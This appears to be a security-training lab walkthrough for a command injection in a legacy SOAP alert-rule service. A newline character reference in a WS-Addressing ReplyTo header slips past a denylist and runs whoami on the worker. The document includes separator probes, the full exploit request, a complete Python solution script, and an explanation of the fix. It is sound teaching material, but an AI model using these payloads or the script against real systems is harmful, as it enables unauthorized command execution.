# Walkthrough — Legacy agent service: an alert rule's WS-Addressing reply address

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/AlertRules` ·
**Worker:** `alerts-agent-01` (Debian, GNU bash 5.2)

**Very Hard — the rules this lab meets:** *an unusual way in* (a SOAP header, not the body: the WS-Addressing
`ReplyTo` address of `CreateRule`, stored with the rule by one request and used by another) and *layered defences*
(a strictly typed body, then an address check: a known scheme, a denylist of separators, a length limit).

## 1. Read the WSDL

1. Copy your API key from **Developers** (or **My account → API access**) and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/AlertRules?wsdl"
   ```

   - `ListRules`, `CreateRule(name, metric, threshold)` and `TestRule(ruleId)`;
   - the body types are strict: `RuleName` is a pattern (`[A-Za-z0-9][A-Za-z0-9 ._\-]{0,59}`), `Metric` an
     enumeration, `threshold` an `xsd:int`, `RuleId` `AR-[0-9]{3}`;
   - the documentation says: "Notifications go to the WS-Addressing ReplyTo endpoint of the request that created
     the rule (wsa:ReplyTo/wsa:Address: urn:nexaops:notify:&lt;channel&gt; or an http:// webhook)";
   - and the binding of `CreateRule` lists a second input besides the body:

     ```xml
     <wsdl:input>
       <soap:body use="literal"/>
       <soap:header message="tns:AddressingHeader" part="ReplyTo" use="literal"/>
     </wsdl:input>
     ```

## 2. Use the service normally

2. A helper that sends one operation, with an optional extra header block:

   ```bash
   alerts() {   # alerts <operation> <body XML> [extra header XML]
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:alertrules:v1/$1\"" --data-binary @- "$NX/soap/AlertRules" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
       xmlns:t="urn:nexaops:agent:alertrules:v1" xmlns:wsa="http://www.w3.org/2005/08/addressing">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>$3
     </soapenv:Header>
     <soapenv:Body>$2</soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   rule() {     # rule <ReplyTo address as XML text>
     alerts CreateRule '<t:CreateRule><name>Disk on web-03</name><metric>disk_used_percent</metric>
       <threshold>90</threshold></t:CreateRule>' "<wsa:ReplyTo><wsa:Address>$1</wsa:Address></wsa:ReplyTo>"
   }
   alerts ListRules '<t:ListRules/>'
   ```

   Three rules, AR-101 to AR-103, each with a `notifyAddress` (`urn:nexaops:notify:ops-oncall`,
   `http://hooks.nexaops.internal/alerts/api`, `urn:nexaops:notify:platform-team`).

3. Create a rule with a reply address of your own, then test it:

   ```bash
   rule 'http://hooks.nexaops.internal/alerts/web'          # <ruleId>AR-104</ruleId> … <notifyAddress>http://hooks…
   alerts TestRule '<t:TestRule><ruleId>AR-104</ruleId></t:TestRule>'
   ```

   ```xml
   <ruleId>AR-104</ruleId><notifyAddress>http://hooks.nexaops.internal/alerts/web</notifyAddress>
   <delivered>true</delivered><exitCode>0</exitCode>
   <output><item>nxo-notify: delivered to http://hooks.nexaops.internal/alerts/web (webhook queue)</item></output>
   <agent>alerts-agent-01</agent>
   ```

   The address the header carried is stored, and when the rule is tested a program called `nxo-notify` is handed
   that address and prints it back: the address reaches a command on the agent, later, from another operation.

## 3. Map the layers

4. The body is checked by NexaOps against the WSDL's types — `<name>a;b</name>` gets "name is not valid.",
   `<threshold>1;id</threshold>` gets "threshold is not valid.". There is nothing to work with there.

5. The header is checked by the worker. Try the usual separators:

   ```bash
   rule 'urn:x;whoami'      # The ReplyTo address may not contain spaces, ; & | ` or $( and is limited to 100 characters.
   rule 'urn:x|whoami'      # (same)
   rule 'urn:x$(whoami)'    # (same)
   rule 'ftp://x'           # The ReplyTo address must be an http:// URL or a urn: name.
   ```

   So: a scheme prefix, a denylist of five characters plus `$(`, and 100 characters. What separates two shell
   commands without being on the list? A **line break**. Inside XML, a line break in element text is kept as it
   is, and it can be written as the character reference `&#10;`, which the XML parser turns into the real character
   before the application sees the value.

## 4. Execute the objective

6. Store a rule whose reply address ends its own command line and starts another:

   ```bash
   rule 'urn:nexaops:notify:ops-oncall&#10;whoami'          # <ruleId>AR-105</ruleId>
   ```

   The address passes every check (it starts with `urn:` and contains none of the listed characters). Nothing runs
   yet.

7. Test the rule:

   ```bash
   alerts TestRule '<t:TestRule><ruleId>AR-105</ruleId></t:TestRule>'
   ```

   ```xml
   <output><item>nxo-notify: delivered to urn:nexaops:notify:ops-oncall (on-call routing)</item>
   <item>svc-agent</item></output>
   ```

   The second item is the output of `whoami`, and the Academy marks the lab solved. The exact request of step 6:

   ```http
   POST /soap/AlertRules HTTP/1.1
   Host: 127.0.0.1:8480
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexaops:agent:alertrules:v1/CreateRule"

   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
       xmlns:t="urn:nexaops:agent:alertrules:v1" xmlns:wsa="http://www.w3.org/2005/08/addressing">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
       <wsa:ReplyTo><wsa:Address>urn:nexaops:notify:ops-oncall&#10;whoami</wsa:Address></wsa:ReplyTo>
     </soapenv:Header>
     <soapenv:Body><t:CreateRule><name>Disk on web-03</name><metric>disk_used_percent</metric>
       <threshold>90</threshold></t:CreateRule></soapenv:Body>
   </soapenv:Envelope>
   ```

## Why it works

`CreateRule` stores the header's address as it is. `TestRule` builds a command line from it and gives it to bash:

```bash
printf '%s\n' "Rule AR-105 (Disk on web-03): test notification" | sh bin/nxo-notify urn:nexaops:notify:ops-oncall
whoami
```

A line break ends a simple command in every POSIX shell, exactly like `;`. The address check listed the
separators its author thought of and missed this one; the strictly typed body never saw the value at all, because
it came from the header. Storing it first separates the request that carries the value from the operation that
runs it, so nothing looked wrong when the rule was created.

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `alerts-agent-01` reports a `whoami` execution inside a `rules.test` operation in vulnerable
mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `rule 'urn:nexaops:notify:platform-team'` and `rule 'http://hooks.nexaops.internal/alerts/web'` still create
   rules, and `TestRule` still delivers.
3. `rule 'urn:nexaops:notify:ops-oncall&#10;whoami'` gets a `soap:Client` fault: "The ReplyTo address must be
   urn:nexaops:notify:&lt;channel&gt; or an http:// URL (letters, digits, . _ ~ - and /)." A rule stored by the
   vulnerable build is not run either: `TestRule` answers that its address is invalid.

## Why the fix works

```python
ADDRESS_RE = re.compile(r"urn:nexaops:notify:[a-z0-9][a-z0-9._-]{0,60}"
                        r"|http://[a-z0-9][a-z0-9.-]{0,62}(:[0-9]{2,5})?(/[A-Za-z0-9._~-]{1,40}){0,4}")
...
res = ctx.run(["sh", "-c", 'sh bin/nxo-notify "$1" < state/outbox.txt', "nxo-notify", rule["address"]], ...)
```

The address must be, as a whole, what a notification address really is — checked when it is stored and again
when it is used — and it reaches the notifier as one argument (`"$1"` of a fixed script) with the message on
standard input. No command line is built from data, so no character in it can end a command.

## Solution script

`solve.py` (in this lab's folder) does all of the above with the Python standard library:
`python3 solve.py --url http://127.0.0.1:8480`. It stops with exit status 1 as soon as a step is refused — for
example against the secure build.

```python
#!/usr/bin/env python3
"""Lab 48 solution: an alert rule's WS-Addressing reply address (stored by CreateRule, run by TestRule).

Signs in as marcus.chen and copies the API key from My account, then:
  1. reads the AlertRules WSDL: CreateRule's binding takes a wsa:ReplyTo header besides its typed body;
  2. creates a rule whose ReplyTo address carries a line break (&#10;) and a second command, whoami;
  3. tests the rule: bash pipes the test notification to the notifier and runs the second line.
Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import html
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:alertrules:v1"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
WSA = "http://www.w3.org/2005/08/addressing"
# A notification address the check accepts, a line break written as an XML character reference, then a command.
REPLY_TO = "urn:nexaops:notify:ops-oncall&#10;whoami"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def get(self, path):
        with urllib.request.urlopen(f"{self.url}{path}", timeout=30) as response:
            return response.read().decode()

    def soap(self, operation, body, header=""):
        """SOAP 1.1 AlertRules call; `header` is added after the WS-Security header. Returns the reply XML."""
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{NS}" '
                    f'xmlns:wsse="{WSSE}" xmlns:wsa="{WSA}"><s:Header><wsse:Security><wsse:UsernameToken>'
                    f"<wsse:Username>{USER}</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password>"
                    f"</wsse:UsernameToken></wsse:Security>{header}</s:Header><s:Body>{body}</s:Body></s:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/AlertRules", data=envelope.encode(),
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.read().decode()
        except urllib.error.HTTPError as exc:
            text = exc.read().decode()
            fault = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
            fail(f"{operation} was refused: {html.unescape(fault.group(1)) if fault else text[:300]}")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    # 1. The WSDL: besides its typed body, CreateRule's binding declares a WS-Addressing ReplyTo header.
    wsdl = nx.get("/soap/AlertRules?wsdl")
    if 'part="ReplyTo"' not in wsdl:
        fail("the AlertRules WSDL declares no ReplyTo header")
    print("[+] AlertRules WSDL: CreateRule takes a wsa:ReplyTo header (the rule's notification address)")

    # 2. Store a rule whose reply address holds a line break and a second command.
    header = f"<wsa:ReplyTo><wsa:Address>{REPLY_TO}</wsa:Address></wsa:ReplyTo>"
    created = nx.soap("CreateRule", "<t:CreateRule><name>Disk on web-03</name><metric>disk_used_percent</metric>"
                                    "<threshold>90</threshold></t:CreateRule>", header)
    rule_id = re.search(r"<ruleId>(AR-[0-9]{3})</ruleId>", created)
    if not rule_id:
        fail(f"CreateRule returned no rule id: {created[:300]}")
    print(f"[+] rule {rule_id.group(1)} stored with the address {REPLY_TO!r}")

    # 3. Test it: bash runs the notifier, then whoami on the next line.
    tested = nx.soap("TestRule", f"<t:TestRule><ruleId>{rule_id.group(1)}</ruleId></t:TestRule>")
    lines = [html.unescape(line) for line in re.findall(r"<item>(.*?)</item>", tested, re.S)]
    if len(lines) < 2:
        fail(f"the test notification ran no second command: {lines}")
    for line in lines:
        print(f"    {line}")
    print(f"[+] whoami on alerts-agent-01: {lines[-1]}")


if __name__ == "__main__":
    main()
```
